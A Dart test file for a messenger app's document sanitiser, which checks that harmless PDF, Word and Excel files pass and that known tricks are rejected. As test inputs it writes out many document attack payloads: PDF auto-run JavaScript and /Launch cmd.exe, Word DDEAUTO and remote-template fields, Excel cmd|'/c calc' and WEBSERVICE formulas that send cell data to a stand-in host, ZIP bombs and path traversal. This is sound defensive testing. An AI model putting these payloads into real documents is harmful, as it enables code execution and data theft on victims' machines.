// Dokumente: Harmlose kommen durch, und jeder bekannte Trick fliegt auf.
import 'dart:convert';
import 'dart:io';
import 'dart:math';
import 'dart:typed_data';

import 'package:flutter_test/flutter_test.dart';
import 'package:fuchsbau_messenger/dokument.dart';
import 'package:fuchsbau_messenger/packen.dart';

Uint8List bytes(String text) => latin1.encode(text);

/// Ein PDF aus fertigen Objekten.
Uint8List pdf(List<String> objekte, {String ende = ''}) => bytes(
      '%PDF-1.7\n${objekte.join('\n')}\n$ende'
      'trailer << /Root 1 0 R >>\n%%EOF\n',
    );

/// Ein Objektstrom mit gepacktem Inhalt.
String strom(
  Map<int, String> objekte, {
  String zusatz = '/Filter /FlateDecode',
  String? laenge,
  String typ = '/Type /ObjStm',
  bool packen = true,
}) {
  final kopf = StringBuffer();
  final inhalt = StringBuffer();
  objekte.forEach((nr, text) {
    kopf.write('$nr ${inhalt.length} ');
    inhalt.write('$text ');
  });
  final roh = bytes('$kopf$inhalt');
  final daten = packen ? zlib.encode(roh) : roh;
  return '9 0 obj << $typ /N ${objekte.length} /First ${kopf.length} $zusatz '
      '/Length ${laenge ?? daten.length} >> stream\n'
      '${latin1.decode(daten)}\nendstream endobj';
}

typedef Eintrag = ({String name, List<int> inhalt});

/// Baut ein ZIP. [vorne] ändert den Namen nur im vorderen Kopf, [luecke]
/// versteckt etwas zwischen den Teilen, [gross] lügt bei der Größe.
Uint8List zip(
  List<Eintrag> teile, {
  String? vorne,
  String luecke = '',
  int? gross,
  int merkmale = 0,
}) {
  final fertig = BytesBuilder();
  final verzeichnis = BytesBuilder();
  Uint8List kopf(List<(int, int)> felder) {
    final b = BytesBuilder();
    for (final (wert, breite) in felder) {
      for (var i = 0; i < breite; i++) {
        b.addByte(wert >> 8 * i & 0xFF);
      }
    }
    return b.takeBytes();
  }

  for (final (nr, t) in teile.indexed) {
    final gepackt = ZLibEncoder(raw: true).convert(t.inhalt);
    final name = utf8.encode(t.name);
    final angaben = [
      ...[(merkmale, 2), (8, 2), (0, 4), (crc32(t.inhalt), 4)],
      ...[(gepackt.length, 4), (gross ?? t.inhalt.length, 4)],
      ...[(name.length, 2), (0, 2)],
    ];
    verzeichnis
      ..add(kopf([(0x02014B50, 4), (20, 2), (20, 2), ...angaben, (0, 10), (fertig.length, 4)]))
      ..add(name);
    fertig
      ..add(kopf([(0x04034B50, 4), (20, 2), ...angaben]))
      ..add(nr == 0 && vorne != null ? utf8.encode(vorne) : name)
      ..add(gepackt)
      ..add(utf8.encode(luecke));
  }
  final ab = fertig.length;
  final laenge = verzeichnis.length;
  fertig
    ..add(verzeichnis.takeBytes())
    ..add(kopf([
      ...[(0x06054B50, 4), (0, 4), (teile.length, 2), (teile.length, 2)],
      ...[(laenge, 4), (ab, 4), (0, 2)],
    ]));
  return fertig.takeBytes();
}

const arten = '<Types><Override PartName="/word/document.xml" ContentType="application/'
    'vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>';

List<Eintrag> wordTeile(
  String text, {
  String inhaltsarten = arten,
  String verweise = '',
  Map<String, List<int>> dazu = const {},
}) =>
    [
      (name: '[Content_Types].xml', inhalt: utf8.encode(inhaltsarten)),
      (
        name: 'word/document.xml',
        inhalt: utf8.encode('<?xml version="1.0" encoding="UTF-8"?>'
            '<w:document><w:body>$text</w:body></w:document>'),
      ),
      (
        name: 'word/_rels/document.xml.rels',
        inhalt: utf8.encode('<Relationships>$verweise</Relationships>'),
      ),
      for (final MapEntry(:key, :value) in dazu.entries) (name: key, inhalt: value),
    ];

Uint8List word(
  String text, {
  String inhaltsarten = arten,
  String verweise = '',
  Map<String, List<int>> dazu = const {},
}) =>
    zip(wordTeile(text, inhaltsarten: inhaltsarten, verweise: verweise, dazu: dazu));

/// Eine Excel-Datei mit einem Tabellenblatt.
Uint8List excel(
  String zellen, {
  String mappe = '',
  String verweise = '',
  Map<String, List<int>> dazu = const {},
}) =>
    zip([
      (
        name: '[Content_Types].xml',
        inhalt: utf8.encode('<Types><Override PartName="/xl/workbook.xml" ContentType="'
            'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>'
            '</Types>'),
      ),
      (name: 'xl/workbook.xml', inhalt: utf8.encode('<workbook>$mappe</workbook>')),
      (
        name: 'xl/worksheets/sheet1.xml',
        inhalt: utf8.encode('<worksheet><sheetData>$zellen</sheetData></worksheet>'),
      ),
      (
        name: 'xl/worksheets/_rels/sheet1.xml.rels',
        inhalt: utf8.encode('<Relationships>$verweise</Relationships>'),
      ),
      for (final MapEntry(:key, :value) in dazu.entries) (name: key, inhalt: value),
    ]);

/// Excels gemerkte Drucker-Einstellungen: vorne ein Name, dann die Längen.
Uint8List drucker({int dahinter = 0}) => Uint8List(220 + 100 + dahinter)
  ..[68] = 220
  ..[70] = 100;

String verweis(String art, String ziel, {String modus = ' TargetMode="External"'}) =>
    '<Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument'
    '/2006/relationships/$art" Target="$ziel"$modus/>';

String feld(String mitte, {String ergebnis = ''}) =>
    '<w:r><w:fldChar w:fldCharType="begin"/></w:r>$mitte'
    '<w:r><w:fldChar w:fldCharType="separate"/></w:r>$ergebnis'
    '<w:r><w:fldChar w:fldCharType="end"/></w:r>';
String befehl(String text) => '<w:r><w:instrText>$text</w:instrText></w:r>';

void main() {
  void ok(String was, Uint8List b, Dokumentart art) =>
      expect(SauberesDokument.pruefenSofort(b), art, reason: was);
  void nein(String was, Uint8List b, String grund) => expect(
        () => SauberesDokument.pruefenSofort(b),
        throwsA(isA<DokumentFehler>().having((f) => f.text, 'Text', contains(grund))),
        reason: was,
      );

  group('PDF', () {
    test('Harmlose kommen durch', () {
      ok('LaTeX', File('test/daten/latex.pdf').readAsBytesSync(), Dokumentart.pdf);
      ok('Text über Skripte', pdf([
        '1 0 obj << /Type /Catalog >> endobj',
        '2 0 obj << /Titel (So geht /JavaScript \\) /Launch) /URI (https://a.de/JavaScript) >> endobj',
        '3 0 obj << /Length 40 >> stream\nBT (/JavaScript /Launch /EmbeddedFile) Tj\nendstream endobj',
      ]), Dokumentart.pdf);
      ok('Objektstrom', pdf([strom({5: '<< /A 1 >>', 6: '[ (x) ]'})]), Dokumentart.pdf);
      ok('Link in eigenem Objekt', pdf([
        '1 0 obj << /S /URI /URI 7 0 R >> endobj',
        '7 0 obj (https://a.de) endobj',
      ]), Dokumentart.pdf);
    });

    test('Skripte, Programme und versteckte Dateien', () {
      for (final (boese, grund) in [
        ('/OpenAction << /S /JavaScript /JS (app.alert(1)) >>', 'JavaScript'),
        ('/OpenAction<</S/JavaScript/JS 5 0 R>>', 'JavaScript'),
        ('/S /J#61va#53cript', 'JavaScript'),
        ('/#4A#53 (x)', 'JavaScript'),
        ('/A (egal \\) /Harmlos) /S /JavaScript', 'JavaScript'),
        ('/A (offen ( und zu) ) /S /JavaScript', 'JavaScript'),
        ('/A <28> % ) (\n /S /JavaScript', 'JavaScript'),
        ('/A > /S /JavaScript', 'JavaScript'),
        // Leseprogramme überlesen eine Klammer, die nicht passt.
        ('/Y [ >> endobj /S /JavaScript', 'JavaScript'),
        ('/S /Launch /F (cmd.exe)', 'Programm startet'),
        ('/Names << /EmbeddedFiles 5 0 R >>', 'versteckte Datei'),
        ('/Subtype /FileAttachment', 'versteckte Datei'),
        ('/AA << /O 5 0 R >>', 'von selbst'),
        ('/S /GoToR /F (\\\\\\\\boese\\\\x)', 'andere Datei'),
        ('/AcroForm << /XFA 5 0 R >>', 'Formular'),
        ('/S /SubmitForm', 'Formular'),
        ('/Subtype /RichMedia', 'Medien'),
        ('/URI (file:///C:/Windows/x.exe)', 'Link'),
        ('/URI (\\\\\\\\boese\\\\freigabe)', 'Link'),
        ('/URI (java\\163cript:alert)', 'Link'),
        ('/URI <66696C653A2F2F2F>', 'Link'),
        ('/URI << /Base (file:///) >>', 'Link'),
      ]) {
        nein(boese, pdf(['1 0 obj << /X [ 1 ] $boese >> endobj']), grund);
      }
    });

    test('Auch in Objektströmen', () {
      const js = '<< /S /JavaScript /JS (x) >>';
      nein('gepackt', pdf([strom({5: js})]), 'JavaScript');
      nein('ungepackt', pdf([strom({5: js}, zusatz: '', packen: false)]), 'JavaScript');
      nein('ohne Typ', pdf([strom({5: js}, typ: '/Typ /Harmlos')]), 'JavaScript');
      nein('Länge gelogen', pdf([strom({5: js}, laenge: '3')]), 'JavaScript');
      nein('Länge negativ', pdf([strom({5: js}, laenge: '-9')]), 'JavaScript');
      nein('Länge woanders', pdf([strom({5: js}, laenge: '8 0 R')]), 'JavaScript');
      nein('hinter offener Klammer', pdf([strom({5: '(', 6: js})]), 'JavaScript');
      nein('Link', pdf([
        '1 0 obj << /URI 5 0 R >> endobj',
        strom({5: '(file:///x)'}),
      ]), 'Link');
      for (final zusatz in [
        '/Filter /LZWDecode',
        '/Filter [/ASCIIHexDecode /FlateDecode]',
        '/Filter /FlateDecode /Filter /LZWDecode',
        '/Filter /FlateDecode /DecodeParms << /Predictor 12 >>',
        '/Filter /FlateDecode /F (andere.bin)',
      ]) {
        nein(zusatz, pdf([strom({5: '1'}, zusatz: zusatz)]), 'nicht prüfen');
      }
    });

    test('Was sich nicht prüfen lässt', () {
      nein('Passwort', pdf(['1 0 obj 1 endobj'], ende: 'trailer << /Encrypt 5 0 R >>\n'), 'Passwort');
      nein('Link fehlt', pdf(['1 0 obj << /URI 7 0 R >> endobj']), 'nicht prüfen');
      nein('leer', pdf([]), 'nicht prüfen');
      nein('Bombe', pdf([strom({5: '(${'a' * (120 * 1000 * 1000)})'})]), 'nicht prüfen');
      final uhr = Stopwatch()..start();
      nein('Bremse', pdf(['1 0 obj ( ' * 200000]), 'nicht prüfen');
      expect(uhr.elapsed.inSeconds, lessThan(20));
    });
  });

  group('Word', () {
    test('Harmlose kommen durch', () {
      for (final name in ['word.docx', 'libreoffice.docx']) {
        ok(name, File('test/daten/$name').readAsBytesSync(), Dokumentart.docx);
      }
      ok('Seitenzahl und Links', word(
        '<w:t>DDEAUTO cmd &amp; Co</w:t>'
        '${feld(befehl(' PAGE  \\* MERGEFORMAT '), ergebnis: '<w:t>3</w:t>')}'
        '${feld(befehl('HYPERLINK "https://a.de" \\o "C:\\\\x"'))}'
        '<w:fldSimple w:instr=" NUMPAGES "/>',
        verweise: verweis('hyperlink', 'https://a.de/?a=1&amp;b=2') +
            verweis('image', 'media/a.png', modus: ''),
        dazu: {'word/media/a.png': [0x89, 0x50, 0x4E, 0x47, 1, 2, 3]},
      ), Dokumentart.docx);
    });

    test('Makros, Programme und eingebettete Dateien', () {
      nein('Makro', word('', dazu: {'word/vbaProject.bin': [1]}), 'andere Datei');
      nein('OLE', word('', dazu: {'word/embeddings/a.xlsx': [1]}), 'andere Datei');
      nein('Vektorgrafik', word('', dazu: {'word/media/a.emf': [1]}), 'Vektorgrafik');
      nein('kein Bild', word('', dazu: {'word/media/a.png': utf8.encode('MZ...')}), 'etwas anderes ausgibt');
      nein('docm', word('', inhaltsarten: arten.replaceAll(
        'vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml',
        'vnd.ms-word.document.macroEnabled.main+xml',
      )), 'Makros');
      nein('nichts', word('', inhaltsarten: '<Types/>'), 'gewöhnliche Datei');
      // Vorne harmlos, aber im Kommentar. In Wirklichkeit steht da „macroEnabled“.
      nein('getarnt', word('', inhaltsarten: '<Types><!-- $arten --><Override '
          'ContentType="vnd.ms-word.document.macro&#69;nabled.main+xml"/></Types>'), 'Makros');
      for (final (art, grund) in [
        ('vbaProject', 'Makros'),
        ('oleObject', 'Objekt'),
        ('control', 'ActiveX'),
        ('aFChunk', 'fremdes Dokument'),
        ('webextensiontaskpanes', 'Add-in'),
      ]) {
        nein(art, word('', verweise: verweis(art, 'x.xml', modus: '')), grund);
      }
      nein('altChunk', word('<w:altChunk r:id="r1"/>'), 'fremdes Dokument');
    });

    test('Heimlich nachladen', () {
      nein('Vorlage', word('', verweise: verweis('attachedTemplate', 'https://boese/x.dotm')), 'Vorlage');
      nein('Bild', word('', verweise: verweis('image', 'https://boese/x.png')), 'nachgeladen');
      nein('Modus klein', word('', verweise: verweis('image', 'x', modus: ' TargetMode="external"')), 'nachgeladen');
      nein('Modus kodiert', word('', verweise: verweis('image', 'x', modus: ' TargetMode="Ext&#101;rnal"')), 'nachgeladen');
      nein('doppelte Angabe', word('', verweise:
          '<Relationship Type="a/attachedTemplate" x:Type="a/hyperlink" Target="https://b" TargetMode="External"/>'), 'nicht prüfen');
      nein('Link auf Datei', word('', verweise: verweis('hyperlink', 'file:///C:/x.exe')), 'Link');
      nein('Link auf Freigabe', word('', verweise: verweis('hyperlink', r'\\boese\x')), 'Link');
      nein('VML-Bild', word('<v:imagedata src="https://boese/x.png"/>'), 'nachgeladen');
      nein('VML-Freigabe', word("<v:imagedata src='//boese/x.png'/>"), 'nachgeladen');
    });

    test('Feldbefehle, auch in Stücken', () {
      for (final text in [
        feld(befehl('DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc"')),
        feld(befehl(' dde ') + befehl('x')),
        feld(befehl('D') + befehl('DE') + befehl('AUTO x')),
        feld(befehl('D<!-- PAGE -->D<?x?>E x')),
        feld(befehl('&#68;DE x')),
        feld('<w:t>DD</w:t>${befehl('E x')}'),
        feld(befehl('INCLUDEPICTURE "https://boese/x.png"')),
        feld(befehl('INCLUDETEXT x')),
        feld(befehl('MACROBUTTON x')),
        feld(befehl('HYPERLINK "file:///c:/x.exe"')),
        feld(befehl('HYPERLINK ') + feld(befehl('IF 1 = 1 x'))),
        feld(feld(befehl('IF 1 = 1 DDE')) + befehl(' x')),
        feld(befehl('D') + feld(befehl('IF 1 = 1 DE'))),
        '<w:fldSimple w:instr="DDE x"/>',
        '<w:fldSimple w:instr=\'D&#x44;E x\'></w:fldSimple>',
        '<w:p a=">"><w:fldSimple w:instr="DDE x"/></w:p>',
        '<w:r><w:fldChar w:fldCharType="begin"/></w:r>${befehl('DDE x')}',
        befehl('DDE x'),
        '<x:r><x:fldChar x:fldCharType="begin"/></x:r><x:instrText>DDE x</x:instrText>',
      ]) {
        nein(text, word(text), 'gesperrt');
      }
    });

    test('Getricktes XML', () {
      List<int> rels(String t) => utf8.encode(t);
      nein('DOCTYPE', word('', dazu: {
        'word/a.xml': rels('<!DOCTYPE x [<!ENTITY a "DDE">]><x>&a;</x>'),
      }), 'nicht prüfen');
      nein('CDATA', word('<w:instrText><![CDATA[DDE x]]></w:instrText>'), 'nicht prüfen');
      nein('UTF-16', word('', dazu: {
        'word/a.xml': [0xFF, 0xFE, for (final z in '<x/>'.codeUnits) ...[z, 0]],
      }), 'nicht prüfen');
      nein('UTF-7', word('', dazu: {
        'word/a.xml': rels("<?xml version='1.0' encoding='utf-7'?><x/>"),
      }), 'nicht prüfen');
      nein('offen', word('<w:p a="'), 'nicht prüfen');
    });

    test('Getricktes ZIP', () {
      final gut = wordTeile('');
      ok('so ist es richtig', zip(gut), Dokumentart.docx);
      nein('zwei Namen', zip(gut, vorne: '[Content_Types].xmL'), 'nicht prüfen');
      nein('Lücke', zip(gut, luecke: 'MZ versteckt'), 'nicht prüfen');
      nein('Größe gelogen', zip(gut, gross: 5), 'nicht prüfen');
      nein('Größe riesig', zip(gut, gross: 0x7FFFFFFF), 'nicht prüfen');
      nein('Passwort', zip(gut, merkmale: 1), 'Passwort');
      nein('davor', Uint8List.fromList([...zip(gut).sublist(0, 4), ...zip(gut)]), 'nicht prüfen');
      nein('dahinter', Uint8List.fromList([...zip(gut), 0]), 'nicht prüfen');
      for (final name in ['../boese.xml', r'word\a.xml', '/a.xml', 'C:a.xml', 'WORD/Document.XML']) {
        nein(name, zip([...gut, (name: name, inhalt: [1])]), 'nicht prüfen');
      }
      nein('Bombe', zip([
        ...gut,
        (name: 'word/a.xml', inhalt: Uint8List(101 * 1000 * 1000)),
      ]), 'nicht prüfen');
    });
  });

  group('Excel', () {
    test('Harmlose kommen durch', () {
      for (final name in ['excel.xlsx', 'libreoffice.xlsx']) {
        ok(name, File('test/daten/$name').readAsBytesSync(), Dokumentart.xlsx);
      }
      ok('Formeln', excel(
        '<f>SUM(A1:A9)</f><f>IF(A1&gt;3,"cmd|x","WEBSERVICE(")</f>'
        '<f>Tabelle1[Summe]*2</f><f>HYPERLINK("https://a.de","Link")</f>'
        '<f>HYPERLINK("#Blatt2!A1")</f><v>DDE|x</v>',
        mappe: '<definedName name="Steuer">0.19</definedName>',
        dazu: {'xl/printerSettings/printerSettings1.bin': drucker()},
      ), Dokumentart.xlsx);
    });

    test('Formeln, die Programme starten oder etwas nachladen', () {
      for (final f in [
        "cmd|'/c calc'!A0",
        "'&quot;'!A1+cmd|'/c calc'!A0&amp;&quot;&quot;",
        '&#99;md&#124;x!A0',
        'c<!-- -->md|x!A0',
        'WEBSERVICE("https://boese/"&amp;A1)',
        '_xlfn.WEBSERVICE (A1)',
        '_xlfn.IMAGE("https://boese/x.png")',
        'RTD("x",,"y")',
        'CALL("urlmon","x")',
        'REGISTER.ID("x","y")',
        'EXEC("calc")',
        'HYPERLINK("file:///C:/x.exe")',
        'hyperlink("C:"&amp;"/x.exe")',
        'HYPERLINK(A1,"Klick")',
      ]) {
        nein(f, excel('<c><f>$f</f></c>'), 'gesperrt');
        nein(f, excel('<conditionalFormatting><formula>$f</formula></conditionalFormatting>'), 'gesperrt');
        nein(f, excel('', mappe: '<definedName name="a">$f</definedName>'), 'gesperrt');
      }
      nein('Auto_Open', excel('', mappe: '<definedName name="_xlnm.Auto_Open">1</definedName>'), 'Makros');
    });

    test('Makros, Verbindungen und Anhängsel', () {
      nein('Makro', excel('', dazu: {'xl/vbaProject.bin': [1]}), 'andere Datei');
      nein('eingebettet', excel('', dazu: {'xl/embeddings/a.docx': [1]}), 'andere Datei');
      nein('kein Drucker', excel('', dazu: {
        'xl/printerSettings/printerSettings1.bin': utf8.encode('MZ${'x' * 300}'),
      }), 'etwas anderes ausgibt');
      nein('hinter dem Drucker', excel('', dazu: {
        'xl/printerSettings/printerSettings1.bin': drucker(dahinter: 8),
      }), 'etwas anderes ausgibt');
      nein('Drucker woanders', excel('', dazu: {'xl/x.bin': drucker()}), 'andere Datei');
      for (final (art, grund) in [
        ('externalLink', 'andere Excel-Datei'),
        ('connections', 'Datenquelle'),
        ('queryTable', 'Datenquelle'),
        ('oleObject', 'Objekt'),
      ]) {
        nein(art, excel('', verweise: verweis(art, 'x.xml', modus: '')), grund);
      }
      nein('Knopf', excel('<xdr:sp macro="[0]!Start"/>'), 'Makros');
      nein('Knopf alt', excel('', dazu: {
        'xl/drawings/v.vml': utf8.encode('<x:ClientData><x:FmlaMacro>Start</x:FmlaMacro></x:ClientData>'),
      }), 'Makros');
      nein('DDE', excel('<ddeLink ddeService="cmd"/>'), 'anderen Programm');
      nein('Link', excel('', verweise: verweis('hyperlink', 'file:///C:/x.exe')), 'Link');
      nein('VML in Word', word('', dazu: {'word/a.vml': utf8.encode('<x/>')}), 'andere Datei');
    });
  });

  test('Anderes geht nicht', () {
    for (final b in [
      Uint8List(0),
      bytes('%PDF'),
      bytes('MZ Programm'),
      bytes('\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1 altes Word'),
      bytes('<html>%PDF-1.7'),
      bytes('{\\rtf1}'),
    ]) {
      nein('$b', b, 'Erlaubt sind PDF');
    }
    nein('zu groß', Uint8List(SauberesDokument.hoechstens + 1), '20 MB');
  });

  test('Zufällig Kaputtes bringt nichts zum Absturz', () {
    final wuerfel = Random(7);
    for (final name in ['latex.pdf', 'word.docx', 'libreoffice.docx', 'excel.xlsx']) {
      final gut = File('test/daten/$name').readAsBytesSync();
      for (var i = 0; i < 300; i++) {
        final b = Uint8List.fromList(gut);
        for (var n = 0; n < 1 + i % 5; n++) {
          b[wuerfel.nextInt(b.length)] = wuerfel.nextInt(256);
        }
        try {
          SauberesDokument.pruefenSofort(
            i.isEven ? b : Uint8List.sublistView(b, 0, wuerfel.nextInt(b.length)),
          );
        } on DokumentFehler {
          // Genau so soll es sein.
        }
      }
    }
  });

  test('Dateinamen werden harmlos', () {
    String n(String roh, [Dokumentart art = Dokumentart.pdf]) {
      final name = SauberesDokument.dateiname(roh, art);
      // Noch einmal säubern darf nichts mehr ändern.
      expect(SauberesDokument.dateiname(name, art), name);
      return name;
    }

    expect(n('Rechnung März.pdf'), 'Rechnung März.pdf');
    expect(n('Brief.PDF', Dokumentart.docx), 'Brief.docx');
    expect(n('Kosten.xlsx', Dokumentart.xlsx), 'Kosten.xlsx');
    expect(n('spiel.exe'), 'spiel.exe.pdf');
    expect(n('Rechnung\u202Efdp.exe'), 'Rechnungfdp.exe.pdf');
    expect(n('../../etc/passwd'), 'passwd.pdf');
    expect(n(r'C:\Windows\x.pdf'), 'x.pdf');
    expect(n('a.pdf.docx.pdf'), 'a.pdf');
    expect(n('a\u200B:b|c?\n.pdf'), 'abc.pdf');
    expect(n('  . .pdf'), 'Dokument.pdf');
    expect(n(''), 'Dokument.pdf');
    expect(n('con.pdf'), '_con.pdf');
    expect(n('LPT1.txt.pdf'), '_LPT1.txt.pdf');
    expect(n('${'x' * 76}.pdf${'y' * 90}').length <= 84, isTrue);
    expect(n('🦊' * 200).runes.length, 84);
  });
}
